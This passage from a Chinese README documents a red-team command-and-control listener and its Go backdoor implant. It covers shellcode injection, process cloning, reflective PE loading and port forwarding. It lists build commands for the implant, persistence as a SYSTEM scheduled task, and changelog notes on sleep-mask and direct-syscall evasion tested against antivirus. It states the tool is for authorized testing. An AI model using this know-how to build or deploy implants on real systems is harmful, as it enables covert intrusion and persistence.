    把 `lateral.builder.go_bin` 指向可执行的 Go 工具链（安装器会自动探测系统
    `go`）；Windows 7 目标另需 `target_go_bin` 的 go 1.20。需要自定义后门源码时
    用 `XT_BUILDER_BEACON_SRC` / `lateral.builder.beacon_src` 覆盖。
11. **注入 / 克隆载荷依赖后门源码树 + Windows 工具链**：`windows_shellcode` 由本节点
    现场按目标架构编译 `beacon_src`（`GOARCH=amd64|386`）并把整份 PE 转成 hex 文本；
    `lateral.builder.go_bin`（或 `target_go_bin`）不可用时注入/克隆在 master 侧会拿到
    可读的生成失败原因。产物比常规载荷大（Go 后门约 7–8 MB → hex 文本约 15 MB），
    取件与注入在目标机上需要数秒；1.9.0 起后门侧反射加载支持 x64 与 x86
    目标（x64 主机可注入/克隆 x64 与 x86/WOW64 进程，x86 主机仅支持 x86 目标；
    旧版后门/旧载荷仍仅 x64）。旧版后门若不支持对应架构的 PE 反射加载，节点仍会按
    任务协议下发，失败原因由后门如实回报。生成时依赖 `file_meta_json` 写入
    `file_node` 路由：缺少路由会直接失败，因此 master 必须传入可达文件节点的
    `meta_json`（正常编排路径已满足）。
12. **端口转发 `transport=lateral` 本节点通道未开放**：0xB5 的 `lateral` 传输要求
    后门把控制/数据 WS 经横向链路 `OPEN(connect)` 承载，本配套后门只实现 `direct`；
    master 只在主机是内网叶子且后门声明 `proxy_relay_v1` 时才会下发该组合，因此
    普通直连主机不受影响。
13. **0xB5 只回执一次受理结果**：长驻转发在后台维护，后续「转发已建立 / 已关闭」
    只写节点日志；转发状态以代理节点的转发列表为准（`proxy.forward.list`）。
14. **反射/注入实例的 bof-pe 插件是进程内执行**：反射加载的载荷没有独立 exe 可
    拉起，`os.Executable()` 指向宿主进程，因此 bof-pe 回退为进程内映射执行（与
    BOF 同一套 0xAB 治理/单会话位/超时语义）。代价是插件原生崩溃（非 Go panic）
    可能带走宿主；独立 exe / 常规 trojan 仍优先子进程隔离。详见
    `beacons/beacon-tcp/HARDENING.md` §2.6。
15. **`payload` 下载服务（`stager`）生成的载荷仍不带 `file_node` 路由**：该服务
    在节点控制台现场编译，没有 `file_meta_json` 上下文；用它投放的实例只具备基础
    后门能力，0xA8/0xA5/0xA6 会如实报「未配置路由」。需要插件/文件面时请用
    `implant.generate`（trojan）或注入/克隆编排生成载荷。
16. **BOF / bof-pe 插件仍仅 windows/amd64 后门支持**：windows/386 后门声明
    `proc_inject_v1` / `proc_clone_v1`，但不声明 `bof_pe_v1`；0xA8 的 bof/pe 类型在
    386 后门上会如实回报平台不支持（elf 仍仅 Linux）。

## 11. 配套后门（随实现目录收录）

后门源码在 [`beacons/beacon-tcp/`](beacons/beacon-tcp/)（独立 Go module，go 1.20），
线协议在 [`beacons/tcpproto/`](beacons/tcpproto/)；本节点的载荷生成、注入与克隆
都直接编译这棵源码树（`-overlay` 注入 `config_default.go` 模板），不依赖 SDK
示例目录：

| 步骤 | 命令（在 `beacons/beacon-tcp` 下） |
|---|---|
| 编译（Win7） | `GOROOT=/path/to/go1.20 GOOS=windows GOARCH=amd64 CGO_ENABLED=0 /path/to/go1.20/bin/go build -trimpath -ldflags "-s -w" -o beacon.exe .` |
| 编译（Win7 x86） | `GOROOT=/path/to/go1.20 GOOS=windows GOARCH=386 CGO_ENABLED=0 /path/to/go1.20/bin/go build -trimpath -ldflags "-s -w" -o beacon-386.exe .` |
| 生成配置 | `beacon.exe -init -listener <节点>:27901 -psk <tcp.json 的 psk>` |
| 常驻（Win7） | 计划任务 `XTBeacon`，`onstart`，`SYSTEM` |
| 编译（Linux） | `CGO_ENABLED=0 GOOS=linux go build -o beacon .` |

后门的 `beacon_id` 由 `hostname|machineID` 派生，与运行账户无关——以 SYSTEM 计划任务
运行与交互式登录会得到同一个标识。

后门靠 `beacon.json` 的 `lateral.role` 决定横向角色（`parent` / `leaf`，不配就是直连后门）；
叶子载荷通常不用手写配置：节点编译时把 `link_id` / `link_key` / 传输与方向注进二进制。

> **嵌入配置与 `beacon.json` 等价**：生成载荷（trojan / 注入 / 克隆 / 横向叶子）
> 的 `-overlay` 配置不再只有回连地址与 PSK，还包含 `sleep_seconds`、`jitter_percent`、
> `startup_delay_seconds`、`sleep_mask_heap` 与 `file_node.plugin_route/push_route`；
> 后门启动时嵌入配置**完全替代**旁置 `beacon.json`。嵌入配置下 `-run-plugin`
> 仍可达（只识别内部参数，其余宿主 argv 一律忽略）；`-mask-test`
> 仍只在手工空配置构建中可用（避免把自检 marker 保留进正式载荷）。
>
> 安装包内置 `beacons/`：安装器会把 `lateral.builder.beacon_src` 预填为
> `<安装目录>/beacons/beacon-tcp`、自动探测 Go 填 `go_bin`，`work_dir` 缺省
> `<安装目录>/build`；第三方部署后无需再放 SDK 示例即可在 master 直接生成载荷。
>
> 注入/克隆载荷由本节点 `GeneratePayload(payload=windows_shellcode)` 现场生成，
> 按 `arch` 编译 `windows/amd64` 或 `windows/386` 后门；后门侧按五段内容用 HTTP
> 拉取路由取回 hex、校验 sha256 后解码并按 PE 反射加载注入（Windows 7 可用）。

> 1.8.0 起，`host.inject` / `host.clone` / `host.proc.kill` / `proxy.forward.create`
> 与文件治理操作需要**对应版本的后门**如实声明下列 caps（master 按主机 caps
> fail-closed 门控；旧后门不会被下发，但操作入口会显示不可用）：
>
> | caps | 对应任务 | 平台 |
> |---|---|---|
> | `proc_kill_v1` | 0xAA 终止进程 | Windows / Linux |
> | `proc_inject_v1` | 0xB4 注入 Shellcode | Windows x64 / x86（按后门架构） |
> | `proc_clone_v1` | 0xA3 进程克隆 | Windows x64 / x86（按后门架构） |
> | `proc_arch_v1` | 进程快照逐进程上报 `x86`/`x64`（供注入/克隆按目标架构选型） | Windows x64 / x86 |
> | `proxy_stream_key_v1` | 0xB5 端口转发（per-stream 密钥） | Windows / Linux |
> | `proxy_socks_v1` | 0xB5 `mode=socks5` 动态目标 | Windows / Linux |

## 12. 自检

```bash
# 监听器：单元 / 协议 / 集成测试（编译集成用例用随仓库的 beacons/beacon-tcp）
go vet ./... && go test ./...

# 配套后门与线协议模块
(cd beacons/beacon-tcp && go test ./...)
(cd beacons/tcpproto && go test ./...)

# 合同自检（黑盒，需要 SDK 里的 workercheck）
cd <SDK 目录>
go run ./cmd/workercheck -addr 127.0.0.1:7970 -key "$(cat key.txt)" -kind listener
# 期望：至少 L2；本节点为 L3（方法集与声明的可选能力全部 PASS）

# 安装包自检（不需要 root，只渲染配置与单元；会预填包内 beacons/ 路径）
cd listener/tcp-listener
bash packaging/package.sh
sh packaging/install.sh --render-only /tmp/tcp-render
```

## 13. 版本与变更

- 节点版本见 [`VERSION`](VERSION)，对外变更见 [`CHANGELOG.md`](CHANGELOG.md)；
- RPC 契约版本见 SDK 的 `xt-worker-contract/v1`（未变）；本节点自声明的协议标识是
  `tcp/v1`，线协议版本见 `beacons/tcpproto`；
- 1.8.1 起：配套后门与线协议模块（`beacons/`）随实现目录收录、随安装包分发，
  安装器预填载荷生成参数；载荷生成与横向链路开关解耦；
- 1.8.2：Windows 载荷默认无控制台窗口（GUI 子系统 + 子进程无窗口）、配套后门
  Sleep Mask 堆加密与 Nt 直调加固、Win7 掩码线程竞态修复；安装包新增
  `uninstall.sh`，`install.sh` 结束时打印节点注册/防火墙/载荷生成能力等下一步提示；
- 1.8.3：生成载荷注入完整 `file_node` 路由与运行参数（修复注入实例 0xA8 插件
  报「未配置插件拉取路由」）；嵌入配置下内部模式可达、反射实例 PE 插件进程内
  回退、反射实例宿主控制台副作用门控；`applyDefaults` 补齐缺省 jitter=20；
- 1.9.0：注入/克隆载荷支持 windows/386（x86）目标与按目标架构编译；配套后门支持
  x86 注入/克隆与 PE32 反射加载、逐进程 `x86`/`x64` 架构上报（`proc_arch_v1`）；
  master 按目标进程架构自动选择 `amd64`/`386` `windows_shellcode`；BOF/PE 插件仍仅
  windows/amd64；
- 1.9.1：睡眠混淆线程挂起竞态加固（预挂起其它线程、挂起前后线程集合校验、
  整段线程栈保留区排除、挂起后 50ms 静置），并让**生成载荷默认关闭睡眠混淆**
  以规避偶发静默退出/掉线（`0xC0000005`/`0xC0000096`/`0xC000001D`/
  `0xC0000409`）；可在 `tcp.json` 的 `lateral.builder.enable_sleep_mask=true`
  显式开启；Win10+360 默认生成载荷、默认文件名直接 WMI 启动 90s 且 A1/A2 正常；
- 1.9.2：参考 Cobalt Strike 改为 in-thread Sleep Mask（`callMaskStub` 在调用方
  线程直接加密/休眠/解密，不创建掩码线程）；默认堆模式 `auto` 改为 `needles`；
  生成载荷恢复默认开启睡眠混淆，`lateral.builder.disable_sleep_mask=true` 可关闭；
- 本仓库收录时配套改动（不改变节点对外版本）：SDK 不再随仓库提交、打包/安装脚本
 按 `xt-package/1` 重写、载荷编译的相对路径问题修复、编译集成用例支持 `XT_BEACON_SRC`。

## 许可证与免责声明

本仓库代码默认以 [MIT](../../LICENSE) 许可证授权。玄同是授权红队 / 渗透测试工具，
只能用于取得明确书面授权的资产与隔离实验环境；使用者需自行确认授权范围并遵守当地
法律法规，作者不对任何未授权使用或由此造成的损失负责。
